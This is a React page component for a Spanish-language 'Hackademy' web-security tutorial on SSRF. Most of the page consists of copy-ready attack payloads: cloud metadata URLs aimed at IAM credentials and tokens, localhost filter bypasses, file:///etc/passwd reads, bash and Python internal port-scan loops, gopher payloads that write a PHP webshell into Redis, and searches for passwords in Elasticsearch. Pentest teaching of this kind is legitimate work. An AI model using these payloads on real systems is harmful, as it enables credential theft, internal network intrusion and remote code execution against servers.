import React, { useState } from 'react';
import './pages.css';

const SSRF = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Web &gt; SSRF
        </div>
        <h1 className="tutorial-title">SSRF – Server Side Request Forgery</h1>
        <p className="tutorial-subtitle">
          Explotación para acceder a servicios internos, bypass de filtros y pivoting
        </p>
        <div className="tutorial-meta">
          <span>🕒 20 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ SSRF, Web Security, Pivoting, Internal Networks</span>
        </div>
      </header>

      <main className="tutorial-content">
        
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA LEGAL:</strong> Solo realiza pruebas SSRF en sistemas autorizados.
        </div>

        {/* METÁFORA INICIAL - PARA FACILITAR LA COMPRENSIÓN */}
        <h2>🧠 Entendiendo SSRF con una metáfora</h2>
        <p>
          Imagina que trabajas en un edificio de oficinas con <strong>seguridad en la entrada</strong>. 
          Tú no puedes pasar directamente a las áreas restringidas, pero hay un <strong>asistente</strong> 
          que sí tiene acceso a todas las habitaciones (servidores internos, bases de datos, etc.).
        </p>
        <p>
          Normalmente, le pides al asistente que traiga documentos de la <strong>sala de juntas pública</strong> 
          (internet externo) y él lo hace sin problema. Pero un día, en lugar de pedirle algo de la sala pública, 
          le dices: <strong>"Ve a la habitación 127 (la sala de servidores), abre el cajón secreto y tráeme lo que hay dentro"</strong>.
        </p>
        <p>
          El asistente, confiado y sin cuestionar, va a esa habitación interna, abre el cajón y te trae los documentos.
          ¡Acabas de engañar al asistente para que acceda a áreas restringidas a las que tú no podías entrar!
        </p>
        <p>
          Eso es exactamente SSRF: el <strong>asistente es el servidor web</strong>, la <strong>sala de juntas pública</strong> 
          son los sitios externos, y la <strong>habitación 127</strong> son los servicios internos (localhost, redes internas, metadatos cloud).
        </p>

        <div className="note-box">
          <strong>📌 Relación metáfora - realidad:</strong>
          <ul style={{ marginTop: '0.5rem' }}>
            <li><strong>Tú (atacante)</strong> → Usuario malicioso que envía peticiones manipuladas</li>
            <li><strong>Asistente con acceso</strong> → Servidor web vulnerable que hace peticiones</li>
            <li><strong>Sala de juntas pública</strong> → Internet externo (dominios públicos)</li>
            <li><strong>Habitación 127 (sala de servidores)</strong> → Localhost (127.0.0.1) y red interna</li>
            <li><strong>Cajón secreto</strong> → Servicios internos (Redis, Elasticsearch, metadatos)</li>
            <li><strong>"Ve a la habitación 127..."</strong> → Payload SSRF que apunta a localhost</li>
            <li><strong>Documentos traídos</strong> → Datos sensibles de la red interna</li>
          </ul>
        </div>

        <h2>¿Qué es SSRF?</h2>
        <p>
          Server-Side Request Forgery (SSRF) es una vulnerabilidad que permite a un atacante 
          hacer que el servidor realice peticiones HTTP a dominios internos o externos no 
          previstos, pudiendo acceder a servicios internos, metadatos cloud o realizar port scanning.
        </p>

        <div className="note-box">
          <strong>🎯 Impacto del SSRF:</strong>
          <ul>
            <li>Acceso a servicios internos (bases de datos, Redis, Elasticsearch)</li>
            <li>Lectura de metadatos cloud (AWS, GCP, Azure)</li>
            <li>Port scanning interno</li>
            <li>File read (file://)</li>
            <li>RCE en casos avanzados</li>
          </ul>
        </div>

        <h2>Parámetros Vulnerables Comunes</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ejemplos de parámetros SSRF</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('?url=, ?path=, ?dest=, ?redirect=, ?uri=, ?file=, ?load=', 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`?url=http://example.com
?path=/images
?dest=/api/user
?redirect=http://target.com
?uri=https://api.com
?load=file.php`}
          </code></pre>
        </div>

        <h2>Técnicas de Explotación</h2>

        <h3>1. Acceso a Localhost</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Acceder a servicios internos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('http://127.0.0.1:80\nhttp://localhost:8080\nhttp://[::1]:3306', 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Diferentes formas de localhost
http://127.0.0.1:80
http://localhost:8080
http://[::1]:3306
http://0.0.0.0:22
http://127.0.0.1:6379  # Redis

# CIDR local
http://127.0.0.1/flag.txt
http://127.0.0.1/admin
http://localhost/internal/api`}
          </code></pre>
        </div>

        <h3>2. Acceso a Metadatos Cloud</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Proveedores cloud</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('http://169.254.169.254/latest/meta-data/\nhttp://metadata.google.internal/\nhttp://169.254.169.254/metadata/instance', 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/admin

# GCP
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure
http://169.254.169.254/metadata/instance?api-version=2017-08-01
http://169.254.169.254/metadata/identity/oauth2/token

# DigitalOcean
http://169.254.169.254/metadata/v1.json`}
          </code></pre>
        </div>

        <h3>3. Bypass de Filtros</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Técnicas de bypass</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('http://127.0.0.1\nhttp://2130706433\nhttp://0x7f000001', 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Diferentes representaciones de 127.0.0.1
http://127.0.0.1
http://2130706433  # Decimal
http://0x7f000001   # Hexadecimal
http://017700000001 # Octal
http://127.127.127.127  # Bypass simple

# Usando redirects
http://redirect.com?url=http://localhost

# Usando DNS
http://localhost.burpcollaborator.net

# URL Encoding
http://127.0.0.1%23@evil.com
http://evil.com#@127.0.0.1

# IPv6 bypass
http://[::ffff:7f00:0001]
http://[::1]:8080

# Usando dominios propios
http://localhost.yourdomain.com`}
          </code></pre>
        </div>

        <h3>4. Protocolos Interesantes</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Otros protocolos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('file:///etc/passwd\ndict://localhost:11211/\ngopher://localhost:8080/_GET / HTTP/1.0', 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# File protocol
file:///etc/passwd
file:///c:/windows/win.ini

# Dict protocol
dict://localhost:11211/
dict://localhost:11211/stats

# Gopher (para construir peticiones complejas)
gopher://localhost:8080/_GET / HTTP/1.0%0d%0aHost: localhost%0d%0a%0d%0a

# FTP
ftp://ftp.example.com/file.txt

# SFTP
sftp://user@internal-server:22/etc/passwd

# SMB
smb://internal-server/share/file`}
          </code></pre>
        </div>

        <h3>5. Port Scanning vía SSRF</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Escaneo de puertos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('for port in {1..65535}; do curl http://target.com/ssrf?url=http://localhost:$port; done', 'code6')}
            >
              {copied === 'code6' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Bash script para escanear puertos
for port in {1..1024}; do
    time=$(curl -s -o /dev/null -w "%{time_total}" http://target.com/ssrf?url=http://localhost:$port)
    echo "Puerto $port: $time"
done

# Python script
import requests
for port in range(1, 1025):
    try:
        r = requests.get(f"http://target.com/ssrf?url=http://localhost:{port}", timeout=3)
        print(f"Port {port}: {r.status_code}")
    except:
        pass`}
          </code></pre>
        </div>

        <h2>Escenarios Avanzados</h2>

        <h3>SSRF a Redis para RCE</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Explotar Redis interno</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('gopher://localhost:6379/_*2%0d%0a$4%0d%0aINFO%0d%0a', 'code7')}
            >
              {copied === 'code7' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Descubrir Redis en puerto 6379
# 2. Usar Gopher para enviar comandos Redis

# Comando: INFO
gopher://localhost:6379/_*2%0d%0a$4%0d%0aINFO%0d%0a

# Comando: CONFIG SET para escribir archivo
gopher://localhost:6379/_*4%0d%0a$6%0d%0aCONFIG%0d%0a$3%0d%0aSET%0d%0a$10%0d%0adir%20/tmp%0d%0a

# Webshell en Redis
gopher://localhost:6379/_*3%0d%0a$3%0d%0aSET%0d%0a$4%0d%0ashell%0d%0a$32%0d%0a<?php system($_GET['cmd']); ?>%0d%0a`}
          </code></pre>
        </div>

        <h3>SSRF a Elasticsearch</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Acceso a Elasticsearch</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('http://localhost:9200/_cat/indices\nhttp://localhost:9200/_search?q=password', 'code8')}
            >
              {copied === 'code8' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Ver índices
http://localhost:9200/_cat/indices

# Buscar datos sensibles
http://localhost:9200/_search?q=password
http://localhost:9200/users/_search?pretty

# Ver configuración
http://localhost:9200/_cluster/health
http://localhost:9200/_nodes/stats`}
          </code></pre>
        </div>

        <h2>Herramientas para SSRF</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Instalación</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('pip3 install ssrfmap\npip3 install gopherus', 'code9')}
            >
              {copied === 'code9' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# SSRFMap
git clone https://github.com/swisskyrepo/SSRFmap
cd SSRFmap
pip3 install -r requirements.txt
python3 ssrfmap.py -r request.txt -p url

# Gopherus (para generar payloads)
git clone https://github.com/tarunkant/Gopherus
cd Gopherus
python2 gopherus.py --exploit mysql

# Burp Suite - Collaborator
# Usar Burp Collaborator para detectar SSRF`}
          </code></pre>
        </div>

        <h2>Bypass de Protecciones</h2>
        
        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Protección</th>
                <th>Bypass</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td>Deny list (bloquea 127.0.0.1)</td>
                <td>Usar 127.0.0.0, 0.0.0.0, localhost, 127.127.127.127</td>
              </tr>
              <tr>
                <td>Allow list (solo dominios.com)</td>
                <td>Crear subdominio que resuelva a 127.0.0.1</td>
              </tr>
              <tr>
                <td>Validación de URL</td>
                <td>Usar redirects, URL encoding, fragmentos</td>
              </tr>
              <tr>
                <td>Filtro de protocolos</td>
                <td>Usar dict, gopher, file si no están bloqueados</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>Cheat Sheet SSRF</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Comandos rápidos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('http://169.254.169.254/latest/meta-data/\nfile:///etc/passwd\ngopher://localhost:8080/_GET / HTTP/1.0\nhttp://localhost:9200/_cat/indices', 'code10')}
            >
              {copied === 'code10' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Metadatos AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/user-data/

# Archivos locales
file:///etc/passwd
file:///c:/windows/win.ini

# Puertos comunes internos
http://localhost:80    # Web
http://localhost:443   # HTTPS
http://localhost:3306  # MySQL
http://localhost:6379  # Redis
http://localhost:9200  # Elasticsearch
http://localhost:5601  # Kibana
http://localhost:8080  # Tomcat/Jenkins
http://localhost:5000  # Flask

# Gopher básico
gopher://localhost:8080/_GET / HTTP/1.0%0d%0aHost: localhost%0d%0a%0d%0a`}
          </code></pre>
        </div>

        <h2>Recursos</h2>
        <ul>
          <li>
            <a href="https://portswigger.net/web-security/ssrf" target="_blank" rel="noopener noreferrer">
              PortSwigger - SSRF
            </a>
          </li>
          <li>
            <a href="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery" target="_blank" rel="noopener noreferrer">
              PayloadsAllTheThings - SSRF
            </a>
          </li>
          <li>
            <a href="https://cobalt.io/blog/a-pentesters-guide-to-server-side-request-forgery-ssrf" target="_blank" rel="noopener noreferrer">
              Cobalt.io - Pentester's Guide to SSRF
            </a>
          </li>
        </ul>

        <div className="tip-box">
          <strong>✅ CHECKLIST SSRF:</strong>
          <ul>
            <li>☐ Probar localhost (127.0.0.1, localhost, 0.0.0.0)</li>
            <li>☐ Probar diferentes representaciones IP (decimal, hex, octal)</li>
            <li>☐ Probar metadatos cloud</li>
            <li>☐ Probar protocolos no HTTP (file://, dict://, gopher://)</li>
            <li>☐ Escanear puertos internos</li>
            <li>☐ Probar bypass de filtros</li>
          </ul>
        </div>

      </main>

      <footer className="tutorial-navigation">
        <a href="/hackademy/jwt-attacks" className="nav-button prev">
          ← JWT Attacks
        </a>
        <a href="/hackademy/subdomain-takeover" className="nav-button next">
          Subdomain Takeover →
        </a>
      </footer>
    </div>
  );
};

export default SSRF;